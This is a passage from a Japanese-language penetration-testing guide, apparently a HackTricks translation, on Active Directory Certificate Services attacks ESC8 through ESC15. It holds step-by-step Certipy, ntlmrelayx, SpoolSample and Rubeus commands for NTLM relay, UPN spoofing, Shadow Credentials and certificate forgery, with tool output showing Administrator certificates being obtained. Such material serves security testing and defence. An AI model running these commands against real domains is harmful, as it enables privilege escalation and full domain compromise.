> **AD CS がインストールされている**環境で、**脆弱な Web 登録エンドポイント**が存在し、**ドメイン コンピューターの登録とクライアント認証**を許可する**証明書テンプレートが少なくとも 1 つ公開されている**場合（既定の **`Machine`** テンプレートなど）、**スプーラーサービスが稼働しているコンピューターは、どれでも攻撃者に侵害される可能性があります**!

AD CSでは、管理者がインストールできる追加のサーバー役割によって提供される、複数の**HTTPベースの登録方法**がサポートされています。HTTPベースの証明書登録用インターフェイスは、**NTLMリレー攻撃**に対して脆弱です。攻撃者は、**侵害したマシンから、受信NTLM認証を行う任意のADアカウントになりすます**ことができます。被害者アカウントになりすました状態で、攻撃者はこれらのWebインターフェイスにアクセスし、**`User`または`Machine`証明書テンプレートを使用してクライアント認証証明書を要求**できます。

- **Web登録インターフェイス**（`http://<caserver>/certsrv/`で利用できる旧式のASPアプリケーション）は、既定でHTTPのみを使用するため、NTLMリレー攻撃を防ぐことができません。さらに、Authorization HTTPヘッダーを介したNTLM認証のみを明示的に許可しているため、Kerberosなどのより安全な認証方式は利用できません。
- **Certificate Enrollment Service**（CES）、**Certificate Enrollment Policy**（CEP）Web Service、および**Network Device Enrollment Service**（NDES）は、既定でAuthorization HTTPヘッダーを介したネゴシエート認証をサポートしています。ネゴシエート認証は、Kerberosと**NTLM**の**両方をサポートする**ため、攻撃者はリレー攻撃中に認証を**NTLMへダウングレード**できます。これらのWebサービスではHTTPSが既定で有効になっていますが、HTTPSだけでは**NTLMリレー攻撃を防ぐことはできません**。HTTPSサービスに対するNTLMリレー攻撃を防ぐには、HTTPSをチャネルバインディングと組み合わせる必要があります。残念ながら、AD CSはIISでチャネルバインディングに必要な認証の拡張保護を有効にしません。<sup>[[6]](#references)</sup>

NTLMリレー攻撃でよくある**問題**は、**NTLMセッションの有効期間が短い**ことと、攻撃者が**NTLM署名を要求する**サービスとやり取りできないことです。

しかし、NTLMリレー攻撃を悪用してユーザーの証明書を取得することで、この制限を克服できます。セッションの継続時間は証明書の有効期間によって決まり、その証明書は**NTLM署名を必須とする**サービスで使用できます。盗まれた証明書の使用方法については、以下を参照してください。


{{#ref}}
account-persistence.md
{{#endref}}

NTLMリレー攻撃のもう1つの制限は、**被害者アカウントが攻撃者の管理下にあるマシンに対して認証を行う必要がある**ことです。攻撃者は待つか、認証を**強制**することができます。


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**悪用**

[**Certify**](https://github.com/GhostPack/Certify)の`cas`は、**有効なHTTP AD CSエンドポイント**を列挙します。<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

`msPKI-Enrollment-Servers`プロパティは、エンタープライズ証明機関（CA）がCertificate Enrollment Service（CES）のエンドポイントを保存するために使用します。ツール**Certutil.exe**を使用して、これらのエンドポイントを解析し、一覧表示できます。

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Certifyによる悪用

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>[Certipy](https://github.com/ly4k/Certipy)による悪用

Certipyは既定で、リレー対象のアカウント名が`$`で終わるかどうかに応じて、`Machine`または`User`テンプレートに基づいて証明書を要求します。別のテンプレートを指定するには、`-template`パラメーターを使用します。

その後、[PetitPotam](https://github.com/ly4k/PetitPotam)のような手法を使って認証を強制できます。ドメインコントローラーを対象とする場合は、`-template DomainController`を指定する必要があります。

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>セキュリティ拡張なし - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>解説

**`CT_FLAG_NO_SECURITY_EXTENSION`**（`0x80000`）は、**`msPKI-Enrollment-Flag`** の値で、ESC9として知られています。この値を設定すると、証明書から`szOID_NTDS_CA_SECURITY_EXT` SID拡張が省略されます。古いESC9の例は、KDCの互換動作（`StrongCertificateBindingEnforcement=1`）または別個の、弱いSchannelマッピング経路に依存しています。値`1`は**過去の互換性設定**であり、現在の既定値ではありません。Microsoftによると、2025年9月9日のWindowsセキュリティ更新プログラム以降、KDCのオーバーライドはサポートされなくなりました。古い手順を適用する前に、対象の実際の更新状況と認証エンドポイントを確認してください。<sup>[[7]](#references)</sup>参照：[Microsoftの展開ガイダンス](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers)。

このフラグの設定が重要となる条件は、次のとおりです。

- 古く、互換性のあるKDCでは、有効な証明書バインドポリシーによってマッピングが許可されていること。または、Schannelエンドポイントで`CertificateMappingMethods`のビット`0x4`を有効にして、UPNマッピングを別途許可していること。
- 証明書の`msPKI-Enrollment-Flag`設定で、`CT_FLAG_NO_SECURITY_EXTENSION`フラグが指定されていること。
- 証明書にクライアント認証EKUが指定されていること。
- 侵害対象となる別のアカウントに対する`GenericWrite`権限があること。

### <span class="translation-source-anchor" id="abuse-scenario"></span>悪用シナリオ

`John@corp.local`が`Jane@corp.local`に対する`GenericWrite`権限を持ち、`Administrator@corp.local`の侵害を目指しているとします。`Jane@corp.local`が登録を許可されている`ESC9`証明書テンプレートでは、`msPKI-Enrollment-Flag`設定に`CT_FLAG_NO_SECURITY_EXTENSION`フラグが指定されています。

まず、`John`の`GenericWrite`権限を利用し、Shadow Credentialsで`Jane`のハッシュを取得します。

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

次に、ドメイン部分`@corp.local`を意図的に省略して、`Jane`の`userPrincipalName`を`Administrator`に変更します。

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

`Administrator@corp.local`は`Administrator`の`userPrincipalName`として引き続き別個の値であるため、この変更は制約に違反しません。

続いて、脆弱性のある`ESC9`証明書テンプレートを使い、`Jane`として証明書を要求します。

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

証明書の`userPrincipalName`には`Administrator`が反映され、「object SID」は含まれていません。

その後、`Jane`の`userPrincipalName`を元の`Jane@corp.local`に戻します。

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

発行された証明書で認証を試みると、`Administrator@corp.local`のNTハッシュが得られます。証明書にドメイン指定がないため、コマンドには`-domain <domain>`を含める必要があります。

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>弱い証明書マッピング - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>解説

ESC10では、2種類の異なる証明書マッピングポリシーがよく取り上げられます。該当する認証を実際に処理するエンドポイントで設定を確認してください。

- Schannelの`CertificateMappingMethods`は`HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel`の下にあり、アプリケーションサーバーでのTLSクライアント証明書マッピングを制御します。UPNビットは`0x4`で、更新済みシステムでの既定値は`0x18`（`0x8 | 0x10`）です。
- KDC の `StrongCertificateBindingEnforcement` は、`HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` に設定され、従来は Kerberos の証明書バインドの互換性を制御していました。値 `1` は現在の既定値として信頼できるものではなく、Microsoft は 2025 年 9 月 9 日の Windows セキュリティ更新プログラムをもって、このオーバーライドのサポートを終了しました。この値の状態だけでは、Schannel の UPN マッピングについては判断できません。<sup>[[7]](#references)</sup>

**ケース 1**

古い KDC が `StrongCertificateBindingEnforcement=0` を適用していた場合の話です。現在のパッチ適用済みシステムではこのオーバーライドはサポートされなくなっているため、更新プログラムの適用状況を確認してください。

**ケース 2**

Schannel のクライアント証明書エンドポイントで、`CertificateMappingMethods` の UPN ビット (`0x4`) が有効になっている場合です。これは KDC の強いバインドの適用とは別の設定であり、登録可能なクライアント認証証明書に加え、マッピング対象のアカウント属性を実効的に制御できることが引き続き必要です。

### <span class="translation-source-anchor" id="abuse-case-1"></span>悪用ケース 1

KDC がまだ `StrongCertificateBindingEnforcement=0` を適用している古い環境では、アカウントの `userPrincipalName` を制御することで、別のアカウントに対する弱いマッピング経路が成立する可能性があります。必要な証明書登録、マッピング、対象 ID、および認証の成功は、それぞれ個別に確認する必要があります。`GenericWrite` ACE やレジストリ値だけでは、アカウントの乗っ取りが成立したとは言えません。

たとえば、`GenericWrite` に対する `Jane@corp.local` 権限を持つ攻撃者が、`Administrator@corp.local` の侵害を狙うとします。この手順は ESC9 と同様で、任意の証明書テンプレートを利用できます。

まず、`Jane` のハッシュを Shadow Credentials を使って取得します。これは `GenericWrite` を悪用するものです。

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

続いて、制約違反を回避するために `@corp.local` の部分を意図的に省略し、`Jane` の `userPrincipalName` を `Administrator` に変更します。

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

その後、既定の `User` テンプレートを使用し、`Jane` としてクライアント認証を有効にする証明書を要求します。

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

次に、`Jane` の `userPrincipalName` を元の値である `Jane@corp.local` に戻します。

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

取得した証明書で認証すると、`Administrator@corp.local` の NT ハッシュが得られます。証明書にドメイン情報が含まれていないため、コマンドでドメインを指定する必要があります。

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>悪用ケース 2

`CertificateMappingMethods` に `UPN` ビットフラグ (`0x4`) が含まれている場合、`GenericWrite` 権限を持つアカウント A は、`userPrincipalName` プロパティのない任意のアカウント B を侵害できます。これには、コンピューターアカウントや組み込みのドメイン管理者 `Administrator` も含まれます。

ここでは、`DC$@corp.local` の侵害を目標とします。まず、`GenericWrite` を悪用し、Shadow Credentials を使って `Jane` のハッシュを取得します。

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

次に、`Jane` の `userPrincipalName` を `DC$@corp.local` に設定します。

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

既定の `User` テンプレートを使用し、`Jane` としてクライアント認証用の証明書を要求します。

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

この処理の後、`Jane` の `userPrincipalName` を元の値に戻します。

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Schannel 経由で認証するには、Certipy の `-ldap-shell` オプションを使用します。認証が成功すると、`u:CORP\DC$` として認証されたことが示されます。

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

LDAP シェルでは、`set_rbcd` などのコマンドでリソースベースの制約付き委任 (RBCD) 攻撃を実行でき、ドメイン コントローラーを侵害できる可能性があります。

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

この脆弱性は、`userPrincipalName`を持たないユーザーアカウントや、`sAMAccountName`と一致しないユーザーアカウントにも及びます。既定では`userPrincipalName`が設定されておらず、LDAP権限が高いため、既定の`Administrator@corp.local`は特に標的になりやすいアカウントです。

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>NTLMをICPRにリレーする - ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>解説

CAサーバーで`IF_ENFORCEENCRYPTICERTREQUEST`が設定されていない場合、RPCサービス経由で署名なしのNTLMリレー攻撃が可能になります。[こちらを参照](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)。<sup>[[10]](#references)</sup>

`certipy`を使って`Enforce Encryption for Requests`が無効になっているかどうかを列挙できます。無効の場合、certipyは`ESC11`の脆弱性を表示します。

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>悪用シナリオ

リレーサーバーをセットアップする必要があります。

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

注: ドメインコントローラーの場合は、DomainControllerで`-template`を指定する必要があります。

または、[sploutchyによるimpacketのフォーク](https://github.com/sploutchy/impacket)を使用します:

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>YubiHSMを使用したADCS CAへのシェルアクセス - ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>解説

管理者は、認証局を設定して、「Yubico YubiHSM2」のような外部デバイスに証明書を保存できます。

CAサーバーのUSBポートにUSBデバイスを接続する場合、またはCAサーバーが仮想マシンであるためUSBデバイスサーバーを使用する場合、YubiHSMでキーを生成して利用するには、キー・ストレージ・プロバイダーに認証キー（「パスワード」と呼ばれることもあります）が必要です。

このキー／パスワードは、レジストリの`HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword`に平文で保存されます。

「[こちら](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)」を参照。<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>悪用シナリオ

シェルアクセスを取得したときにCAの秘密キーが物理USBデバイスに保存されていれば、そのキーを復元できる可能性があります。

まず、CA証明書（これは公開情報です）を取得し、次の操作を行います:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

最後に、certutilの`-sign`コマンドを使用して、CA証明書とその秘密キーで任意の新しい証明書を偽造します。

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>OIDグループリンクの悪用 - ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>解説

`msPKI-Certificate-Policy`属性を使うと、証明書テンプレートに発行ポリシーを追加できます。発行ポリシーを担う`msPKI-Enterprise-Oid`オブジェクトは、PKI OIDコンテナーの構成名前付けコンテキスト（CN=OID,CN=Public Key Services,CN=Services）で確認できます。このオブジェクトの`msDS-OIDToGroupLink`属性を使って、ポリシーをADグループにリンクできます。これにより、証明書を提示したユーザーを、そのグループのメンバーであるかのようにシステムで認可できます。[こちらを参照](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53)。<sup>[[12]](#references)</sup>

言い換えると、ユーザーに証明書の登録権限があり、その証明書がOIDグループにリンクされている場合、ユーザーはこのグループの権限を継承できます。

OIDToGroupLinkを見つけるには[Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1)を使用します。

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>悪用シナリオ

ユーザー権限を見つけるには、`certipy find`または`Certify.exe find /showAllPermissions`を使用できます。

`John`に`VulnerableTemplate`への登録権限がある場合、そのユーザーは`VulnerableGroup`グループの権限を継承できます。

必要なのはテンプレートを指定するだけです。そうすれば、OIDToGroupLinkの権限を持つ証明書を取得できます。

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>明示的な証明書マッピングの悪用 — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>解説

https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mappingの説明は非常に詳しいものです。以下に原文を引用します。<sup>[[14]](#references)</sup>

ESC14は、主にActive Directoryのユーザーまたはコンピューターアカウントにおける`altSecurityIdentities`属性の誤用や安全でない設定によって生じる、「弱い明示的な証明書マッピング」の脆弱性を扱います。この複数値属性を使うと、管理者は認証目的でX.509証明書をADアカウントに手動で関連付けることができます。この属性に値が設定されている場合、明示的なマッピングによって既定の証明書マッピングロジックが上書きされることがあります。既定のロジックでは通常、証明書のSANに含まれるUPNまたはDNS名、あるいは`szOID_NTDS_CA_SECURITY_EXT`セキュリティ拡張に埋め込まれたSIDが使用されます。

証明書を識別するために`altSecurityIdentities`属性で使用される文字列値の範囲が広すぎる、推測が容易である、一意でない証明書フィールドに依存している、または簡単になりすませる証明書要素を使用している場合、そのマッピングは「弱い」とみなされます。攻撃者が、特権アカウントに対してこのように弱く定義された明示的なマッピングと属性が一致する証明書を入手または作成できれば、その証明書を使って当該アカウントとして認証し、なりすますことができます。

弱い可能性がある`altSecurityIdentities`マッピング文字列の例：

- 一般的なSubject Common Name（CN）のみでマッピングする場合。例：`X509:<S>CN=SomeUser`。攻撃者は、セキュリティの低いソースからこのCNを持つ証明書を入手できる可能性があります。
- シリアル番号やサブジェクトキー識別子などでさらに限定せず、汎用的すぎるIssuer Distinguished Name（DN）またはSubject DNを使用する場合。例：`X509:<I>CN=SomeInternalCA<S>CN=GenericUser`。
- 攻撃者が正規に入手できる証明書、または偽造できる証明書（CAを侵害した場合や、ESC1のような脆弱なテンプレートを見つけた場合）で満たせる可能性がある、その他の予測可能なパターンや暗号学的でない識別子を使用する場合。

`altSecurityIdentities`属性は、次のようなさまざまなマッピング形式に対応しています。

- `X509:<I>IssuerDN<S>SubjectDN`（Issuer DNとSubject DN全体でマッピング）
- `X509:<SKI>SubjectKeyIdentifier`（証明書のSubject Key Identifier拡張の値でマッピング）
- `X509:<SR>SerialNumberBackedByIssuerDN`（Issuer DNで暗黙的に限定されたシリアル番号でマッピング）—これは標準形式ではなく、通常は`<I>IssuerDN<SR>SerialNumber`です。
- `X509:<RFC822>EmailAddress`（SANのRFC822名、通常はメールアドレスでマッピング）
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey`（証明書の公開鍵の生データのSHA1ハッシュでマッピング — 一般に強固）

これらのマッピングの安全性は、マッピング内の識別子に依存します。Microsoft は、メールアドレスやサブジェクト名に基づくマッピング（`X509:<RFC822>`を含む）を**弱い**と分類しています。完全適用モードでは、強力なマッピングを持たない証明書は拒否されます。また、2025 年 9 月の Windows セキュリティ更新プログラムにより、互換モードに戻すオプションは削除されました。したがって、弱いマッピングだけでは、現在の信頼できるなりすまし手段にはなりません。弱いマッピングのシナリオを評価する前に、ドメインコントローラーの実際のパッチ適用レベルと証明書マッピングの動作を確認してください。`altSecurityIdentities`への書き込み権限は、別の調査の手掛かりです。適切な信頼済み証明書を持つ攻撃者は、有効なアクセス許可と証明書の検証を条件として、**強力な**明示的マッピングを追加できる可能性があります。[Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers)および[ESC14 に関する調査](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)を参照してください。

証明書認証の失敗についても原因を診断する必要があります。証明書自体が有効でも、対象アカウントが無効になっていたり、パスワードの有効期限が切れていたりすると、ログインできないことがあります。

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>悪用シナリオ

ESC14 は、Active Directory（AD）の**明示的な証明書マッピング**、具体的には`altSecurityIdentities`属性を標的とします。この属性が設定されている場合（設計上または設定ミスによるものを問わず）、攻撃者はマッピングに一致する証明書を提示してアカウントになりすますことができます。

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>シナリオ A：攻撃者が`altSecurityIdentities`に書き込める

 **前提条件**：攻撃者が対象アカウントの`altSecurityIdentities`属性への書き込み権限を持っているか、対象の AD オブジェクトに対する以下のいずれかの権限を付与する権限を持っている：  
- プロパティ`altSecurityIdentities`への書き込み  
- プロパティ`Public-Information`への書き込み  
- プロパティへの書き込み（すべて）  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- 所有者*。
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>シナリオ B：対象に X509RFC822（メールアドレス）による弱いマッピングが設定されている

- **過去の状況または条件付きの前提条件**：対象の`altSecurityIdentities`に弱い X509RFC822 マッピングが設定されており、攻撃者が登録者の`mail`属性を編集でき、適切なテンプレートにより、そのメールアドレスが、競合する SID バインドのないクライアント認証証明書に含まれる。認証には、弱いマッピングを引き続き受け入れる環境も必要です。完全適用では、弱いマッピングのみの証明書は拒否されます。`mail`属性に書き込めることだけでは、手掛かりにすぎません。
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>シナリオ C：対象に X509IssuerSubject マッピングが設定されている

- **前提条件**：対象の`altSecurityIdentities`に、弱い X509IssuerSubject 明示的マッピングが設定されている。攻撃者は、対象の X509IssuerSubject マッピングのサブジェクトと一致するように、被害者プリンシパルの`cn`属性または`dNSHostName`属性を設定できる。その後、攻撃者は被害者として証明書を登録し、その証明書を使って対象として認証できます。
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>シナリオ D：対象に X509SubjectOnly マッピングが設定されている

- **前提条件**：ターゲットの`altSecurityIdentities`に、弱いX509SubjectOnly明示的マッピングが設定されています。攻撃者は、被害者プリンシパルの `cn` または `dNSHostName` 属性を、対象の X509SubjectOnly マッピングのサブジェクトと一致するように設定できます。その後、攻撃者は被害者として証明書を登録し、その証明書を使ってターゲットとして認証できます。
### <span class="translation-source-anchor" id="concrete-operations"></span>具体的な操作
#### <span class="translation-source-anchor" id="scenario-a"></span>シナリオ A

証明書テンプレート`Machine`の証明書を要求する

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 証明書を保存して変換

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 認証（証明書を使用）

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

クリーンアップ（任意）

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

さまざまな攻撃シナリオにおける、より具体的な攻撃手法については、以下を参照してください：[adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0)。<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>EKUwu アプリケーション ポリシー（CVE-2024-49019）- ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>解説

[ESC15の元となる研究](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)では、V1テンプレートの要求で指定されたアプリケーション ポリシーが、設定済みの拡張キー使用法を上書きできる仕組みを説明しています。**未修正の発行 CA**。<sup>[[15]](#references)</sup>候補にはさらに、必要なサブジェクト／要求プロパティを許可し、承認や署名の必須条件による妨げがない、公開済みで登録可能なテンプレートが必要です。登録権限があるだけでは、悪用された証拠にはなりません。証明書要求エージェントの使用には、適切な2つ目のテンプレートと登録エージェントに対する制限が関係する場合もあります。この経路が成立すると主張する前に、CAのパッチ適用状況と発行結果を確認してください。

### <span class="translation-source-anchor" id="abuse-7"></span>悪用

[Certipy の権限昇格に関するドキュメント](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu)には、より詳細な使用例が記載されています。<sup>[[14]](#references)</sup>


Certipy の `find` コマンドを使用すると、CA にパッチが適用されていない場合に ESC15 の影響を受ける可能性がある V1 テンプレートを特定できます。

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>シナリオ A: Schannel を介した直接的ななりすまし

**ステップ 1:「Client Authentication」アプリケーション ポリシーと対象の UPN を注入して証明書を要求する。** 攻撃者 `attacker@corp.local` は、登録者が指定するサブジェクトを許可する V1 テンプレート「WebServer」を使用して、`administrator@corp.local` を標的にします。

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`：「申請者がサブジェクトを指定」が有効になっている脆弱な V1 テンプレート。
- `-application-policies 'Client Authentication'`: CSR の Application Policies 拡張に OID `1.3.6.1.5.5.7.3.2` を挿入します。
- `-upn 'administrator@corp.local'`: なりすまし用にSAN内のUPNを設定します。

**手順 2: 取得した証明書を使用して Schannel（LDAPS）経由で認証します。**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>シナリオ B：登録エージェントの悪用による PKINIT/Kerberos なりすまし

**ステップ 1：「Certificate Request Agent」のアプリケーション ポリシーを挿入して、V1 テンプレート（「Enrollee supplies subject」）から証明書を要求します。** この証明書は、攻撃者（`attacker@corp.local`）が登録エージェントになるためのものです。ここでは、目的がエージェント機能の取得であるため、攻撃者自身の ID に UPN は指定しません。

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`：OID `1.3.6.1.4.1.311.20.2.1` を挿入します。

**ステップ 2：「エージェント」証明書を使用して、特権ユーザーに代わって証明書を要求します。** これは ESC3 に似た手順で、ステップ 1 の証明書をエージェント証明書として使用します。

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**ステップ 3：「代理」証明書を使用して、特権ユーザーとして認証します。**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>CA でセキュリティ拡張機能が無効（グローバル）-ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>解説

